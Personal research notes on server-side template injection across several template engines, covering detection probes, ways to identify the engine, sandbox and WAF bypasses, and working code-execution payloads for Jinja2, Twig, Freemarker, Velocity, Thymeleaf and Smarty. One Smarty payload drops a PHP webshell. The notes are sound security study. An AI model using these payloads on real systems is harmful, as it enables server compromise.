# SSTI Deep Research Notes

Personal research notes — SSTI across template engines from CTFs, audits, and fuzzing sessions.
Last updated: 2026-06-10

---

## What Makes SSTI Different from Other Injection

SSTI is interesting because the exploitation surface is the template engine's runtime
environment, not a database or OS shell. You're living inside the language's object model.
The attack is fundamentally: inject template syntax, evaluate expressions, walk the object
graph until you reach something that executes code.

Different engines have different object models and different sandboxes. That's why SSTI
isn't one vulnerability — it's a class that needs to be learned per-engine.

The other thing that makes SSTI interesting: it's often introduced by developers who think
they're being clever. `render_template_string(user_input)` is almost always a mistake, but
developers write it because it looks like it "should work."

---

## Detection: Confirming SSTI Exists

### The Polyglot Probe

Before identifying which engine, probe with expressions that evaluate differently in each:

```
${{<%[%'"}}%\.
```

This is Burp Suite's polyglot. It'll cause errors in most engines, but the error messages
are different and reveal which engine is running.

### Math-based Canaries

These are the classic first probes:

```
{{7*7}}          -> 49  (Jinja2, Twig, some others)
${7*7}           -> 49  (Freemarker, Velocity, Thymeleaf)
#{7*7}           -> 49  (Ruby ERB)
*{7*7}           -> 49  (Thymeleaf)
{{7*'7'}}        -> 7777777  (Jinja2)  vs  49 (Twig)
```

The `{{7*'7'}}` trick is genuinely useful: Jinja2 multiplies the string 7 seven times
(Python semantics), Twig does numeric multiplication (PHP semantics). This distinguishes
those two engines specifically since they use identical delimiters.

### Error-based Identification

Inject obviously invalid template syntax and read the error:
- `${class.forName}` errors look different in Freemarker vs. Spring EL
- Stack trace packages reveal the tech stack
- Error pages sometimes show the template engine version

---

## Jinja2 (Python)

### Detection

Inject `{{7*7}}`. If you see `49`, you're probably in Jinja2 (or possibly Twig, but
confirm with `{{7*'7'}}` — Jinja2 returns `7777777`, Twig returns `49`).

Also: `{{config}}` dumps the Flask config object in many apps. That's sensitive on its own
and also confirms Jinja2.

### Why the MRO Chain Works

Jinja2 runs Python code within its evaluation context. The sandbox goal is to prevent
access to dangerous Python builtins. The escape works by walking Python's Method Resolution
Order (MRO) — the chain of base classes every Python object inherits from.

Every Python object inherits from `object`. `object` has subclasses. Some of those
subclasses are dangerous (subprocess, os, etc.). The attack is: find `object`, enumerate
`__subclasses__()`, find a useful one, invoke it.

### The Classic MRO-based RCE Chain

```python
# Starting from any string (or any object you control)
# Step 1: Get the class of the string
"".__class__

# Step 2: Walk MRO to reach object base class
"".__class__.__mro__[1]
# Returns <class 'object'>
# Note: index depends on MRO depth. For str it's [1], but always verify.

# Step 3: Get all subclasses of object
"".__class__.__mro__[1].__subclasses__()
# Returns a long list of classes

# Step 4: Find subprocess.Popen in the list
# The index varies between Python versions and application imports
# Need to find it dynamically or by brute force

# Step 5: Execute command
"".__class__.__mro__[1].__subclasses__()[N]("id",shell=True,stdout=-1).communicate()
```

In a Jinja2 template:

```
{{ "".__class__.__mro__[1].__subclasses__() }}
```

This dumps the subclass list. Then you identify the index for `subprocess.Popen` and use:

```
{{ "".__class__.__mro__[1].__subclasses__()[N]("id",shell=True,stdout=-1).communicate() }}
```

### Finding Popen Without Knowing the Index

Since the index varies, use a loop or filter:

```
{% for x in "".__class__.__mro__[1].__subclasses__() %}
  {% if "Popen" in x.__name__ %}{{ x("id",shell=True,stdout=-1).communicate() }}{% endif %}
{% endfor %}
```

Or find it via string search in the subclass dump, then use the numeric index.

### Alternative: __import__ via Builtins

If the subclass approach is blocked, sometimes `__builtins__` is accessible:

```
{{ config.__class__.__init__.__globals__['__builtins__']['__import__']('os').popen('id').read() }}
```

Or via `request` in Flask templates:

```
{{ request.__class__.__mro__[1].__subclasses__() }}
{{ request.application.__globals__.__builtins__.__import__('os').popen('id').read() }}
```

### Alternative: cycler, joiner, namespace Globals

In Jinja2 with Flask, the `cycler` object is often available and has globals accessible:

```
{{ cycler.__init__.__globals__.os.popen('id').read() }}
```

This is cleaner than the MRO chain and works when `cycler` is in scope.

### Jinja2 Sandbox Escapes: What Actually Gets Blocked

The Jinja2 sandbox (`SandboxedEnvironment`) blocks:
- Direct attribute access to `__class__`, `__mro__`, `__subclasses__`
- Access to `__builtins__`

But common bypasses:
- `|attr()` filter: `"".__class__` blocked but `""|attr("__class__")` sometimes isn't
- `__init__`, `__globals__` may not be blocked
- Accessing attributes through `request`, `config`, `g` objects in Flask context
- `lipsum` function in Jinja2 has globals accessible

The sandbox is genuinely hard to use correctly. PortSwigger's research has found multiple
bypasses even in supposedly sandboxed environments.

---

## Twig (PHP)

### Detection

`{{7*7}}` returns `49`. To distinguish from Jinja2: `{{7*'7'}}` returns `49` in Twig
(PHP numeric coercion) vs `7777777` in Jinja2 (Python string repetition).

### Twig's Object Model

Twig doesn't give you Python's rich reflection. PHP has its own class system. The
classic Twig SSTI chain uses PHP's class instantiation features:

```twig
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
```

Breaking this down:
- `_self` is Twig's reference to the current template
- `.env` accesses the Twig environment object
- `registerUndefinedFilterCallback("exec")` registers PHP's `exec` as the callback for
  unknown filters
- `getFilter("id")` triggers the callback with "id" as the argument — which runs `exec("id")`

### Alternative Twig Chain

```twig
{{["id"]|map("system")|join}}
```

In newer Twig versions, the `map` filter can apply any callable. If `system` is callable
and available, this works directly. Blocked in some configurations where PHP function
callability in Twig is restricted.

### Twig Version Differences

Twig 1.x and 2.x have different sandbox implementations. Twig 3.x is stricter. The
`_self.env` trick works in 1.x but may be blocked in 2.x+ depending on sandbox config.

Always check the Twig version from error messages or headers before assuming a chain works.

---

## Freemarker (Java)

### Detection

Uses `${...}` syntax. `${7*7}` returns `49`. Also `<#assign>` directive syntax.
Errors typically show `freemarker.template.*` package names.

### Freemarker Attack Surface

Freemarker runs in JVM and has access to Java's reflection system. Key vectors:

**Execute via freemarker.template.utility.Execute:**

```
<#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id") }
```

`Execute` is a built-in Freemarker class designed for executing system commands. It's
literally in the standard library. If the ClassResolver allows it (default in older
versions), this is trivial RCE.

**ObjectConstructor:**

```
<#assign obj="freemarker.template.utility.ObjectConstructor"?new()>
${ obj("java.lang.ProcessBuilder","id") }
```

**JythonRuntime (when Jython is in classpath):**

```
<#assign jython="freemarker.template.utility.JythonRuntime"?new()>
<@jython>import os; os.system("id")</@jython>
```

### Freemarker Sandbox

Freemarker's `MemberAccessPolicy` controls what class members are accessible. Modern
applications should configure `TemplateClassResolver.SAFER_RESOLVER` or
`TemplateClassResolver.ALLOWS_NOTHING_RESOLVER` to block class instantiation via `?new()`.

But many apps don't configure this. The defaults are permissive.

### Surprising Freemarker Behavior

The `?new()` built-in can instantiate any class that's on the classpath and implements
`TemplateModel`. This includes classes from the JVM, Spring, and application dependencies.
In a Spring Boot app, there are typically hundreds of classes available — some of them
can reach filesystem, network, or process execution.

---

## Velocity (Java)

### Detection

Velocity uses `$variable` and `#directive` syntax. `${7*7}` doesn't evaluate (Velocity
uses `${}` for references not expressions), but `#set($x = 7*7)$x` returns `49`.

### Velocity RCE Chain

```velocity
#set($x='')
#set($rt = $x.class.forName('java.lang.Runtime'))
#set($chr = $x.class.forName('java.lang.Character'))
#set($str = $x.class.forName('java.lang.String'))
#set($ex = $rt.getMethod('exec',''.class).invoke($rt.getMethod('getRuntime').invoke(null),'id'))
$ex.waitFor()
#set($out = $ex.inputStream)
#set($sc = $x.class.forName('java.util.Scanner').getDeclaredConstructors()[0])
#set($tmp = $sc.newInstance($out))
$tmp.useDelimiter('\A').next()
```

This is verbose but reliable. Velocity doesn't restrict Java reflection, so you can reach
`Runtime.exec()` directly.

### Simpler Velocity Chain (if ClassTool available)

If Velocity Tools (`ClassTool`) is in scope:

```velocity
$class.inspect("java.lang.Runtime").type.getRuntime().exec("id")
```

### Velocity's Design Philosophy and Why It's Exploitable

Velocity was designed as a view layer, not a user-input renderer. It has essentially no
sandboxing. The documentation even says to not pass untrusted input to the engine. Yet
it gets used as a configurable template system in enterprise Java apps (JIRA, Confluence
historically, email template editors) — and that's where SSTI shows up.

---

## Pebble (Java)

### Detection

Pebble uses `{{ }}` like Jinja2 and Twig. Distinguish via error messages or behavior.
`{{ 7 * 7 }}` returns `49`.

### Pebble Attack Surface

Pebble is more modern and security-conscious than Velocity. By default it restricts
access to class methods. But:

```pebble
{{ someObject.class.protectionDomain.codeSource }}
```

Can reveal classpath information. Full RCE usually requires finding a way to invoke
`Runtime` via method chains on objects already in the template context.

If the template context includes a Spring Bean or HTTP request object, the attack surface
expands significantly via Spring EL injection through accessible properties.

### Pebble Difference from Jinja2

Pebble doesn't give you `__subclasses__()` style reflection. It uses Java reflection
and is more restrictive. I've found Pebble harder to exploit than the other engines —
context-dependent objects matter more here.

---

## Smarty (PHP)

### Detection

Smarty uses `{...}` delimiters (configurable). `{7*7}` returns `49` by default.

### Smarty Security Mode

Smarty has a security mode (`$smarty->enableSecurity()`) that restricts PHP function
calls. Without it:

```smarty
{system('id')}
{php}echo shell_exec('id');{/php}
```

The `{php}` tag executes raw PHP — trivial RCE if enabled (deprecated in Smarty 3.1,
removed in 4.x).

### Smarty Sandbox Escape

With security mode enabled and `{php}` disabled, the common bypass:

```smarty
{$smarty.template_object->smarty->registered_plugins}
```

Enumerate registered plugins — sometimes custom plugins are registered that expose
dangerous functionality. Also:

```smarty
{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php passthru($_GET['cmd']); ?>",self::clearConfig())}
```

This uses Smarty's internal file writing class to drop a webshell.

---

## Engine Comparison: Key Behavioral Differences

| Engine      | Lang | Sandbox | Default Dangerous | Delimiter       |
|-------------|------|---------|-------------------|-----------------|
| Jinja2      | Py   | Optional | No (sandboxed by default with SandboxedEnv) | `{{ }}` |
| Twig        | PHP  | Optional | Partially         | `{{ }}`         |
| Freemarker  | Java | Optional | Yes               | `${ }`, `<#>` |
| Velocity    | Java | None    | Yes               | `${}`, `#`     |
| Pebble      | Java | Partial  | Less so           | `{{ }}`         |
| Smarty      | PHP  | Optional | Yes (without sec) | `{ }`           |

The most dangerous in default configs: Freemarker and Velocity. Both are Java, both
assume trusted templates.

---

## Cross-Engine Polyglot for Detection

When you don't know the engine and want to test one payload:

```
${{"z".class.forName("java.lang.Runtime").getRuntime().exec(["id"])}}a{{7*7}}b${{7*7}}
```

This mixes Freemarker/Velocity Java reflection syntax with Jinja2/Twig math. Parse
the result to identify which part evaluated.

---

## Context-Specific SSTI Vectors

### Flask/Jinja2 Context Objects

Always available in Flask templates by default:
- `config` — Flask configuration (secrets, DB URLs, etc.)
- `request` — HTTP request object
- `session` — session dictionary
- `g` — application context globals

```
{{ config.SECRET_KEY }}
{{ request.environ }}
```

Even without RCE, reading `config.SECRET_KEY` is critical — it signs Flask sessions.

### Spring Boot Thymeleaf

Thymeleaf uses `${...}` which is Spring EL. SSTI here is Spring EL injection.

```
${T(java.lang.Runtime).getRuntime().exec('id')}
```

The `T()` operator in Spring EL accesses static types. This is Spring EL's "reflection"
entry point. Similar to Freemarker's `?new()`.

Context objects in Thymeleaf templates expose the full Spring context, which means
access to `ApplicationContext`, all beans, and therefore a huge attack surface.

---

## Filter/WAF Bypass Techniques

### Jinja2 Attribute Access Bypass

If `__class__` is blocked as a string:

```python
# Using getattr style
()|attr("\x5f\x5fclass\x5f\x5f")
# Or concatenation within template
()|attr("__cla"+"ss__")
# Or via request args
()|attr(request.args.a)   # pass a=__class__ in URL params
```

### Bypassing Blocked Keywords

If specific words are blocked by a WAF:
- Use string concatenation: `"__cl"+"ass__"`
- Use hex encoding in attr filter
- Use `request.args` or `request.form` to pass blocked strings as parameters
- Use `|join` or `|reverse` to construct strings dynamically

---

## Dead Ends and Surprises

- **Jinja2 Sandbox is actually well-maintained**: Unlike popular belief, recent Jinja2
  sandbox releases patch bypass chains quickly. The MRO chain that worked 3 years ago
  is blocked in current sandboxed environments. Always test against the specific version.

- **Freemarker's TemplateClassResolver is often misconfigured**: Spent time on an engagement
  expecting RCE via `Execute?new()` only to find it was blocked. But `ObjectConstructor`
  wasn't. Always try multiple chains.

- **Twig in Drupal**: Drupal has a custom Twig environment with additional sandboxing.
  The standard Twig SSTI chains don't work directly. Need to look at Drupal-specific
  objects in the template context.

- **Velocity in email templates**: A surprising number of enterprise apps use Velocity
  to render email templates and allow users to customize them. This is frequently
  forgotten as a SSTI vector because it's not a "web page."

- **Smarty with custom delimiters**: Smarty allows delimiter customization. I've seen
  apps change delimiters to `{%` and `%}` as an XSS mitigation — it doesn't stop SSTI.
  Check source/error messages for the actual configured delimiters.

---

## Identification Decision Tree

```
1. Does {{7*7}} return 49?
   YES -> Jinja2, Twig, Pebble, or similar
     1a. Does {{7*'7'}} return 7777777?
         YES -> Jinja2 (Python string multiplication)
         NO  -> Twig (PHP numeric coercion gives 49)
   NO  -> Try ${7*7}
     2a. Returns 49? -> Freemarker, Velocity, Spring EL
       Check error message for Java stack trace package names
       freemarker.* -> Freemarker
       org.apache.velocity.* -> Velocity
       org.springframework.* -> Spring EL / Thymeleaf

2. Does {7*7} return 49? -> Smarty
3. Does #{7*7} return 49? -> Ruby ERB or Slim
4. Does <%=7*7%> return 49? -> Ruby ERB directly
```

---

## References

- PayloadsAllTheThings SSTI section
- HackTricks SSTI page
- PortSwigger Jinja2 sandbox escape research
- Orange Tsai's presentation on Java template injection
- Burp Suite's SSTI scanner methodology
- "Server-Side Template Injection" — James Kettle (PortSwigger, original research)
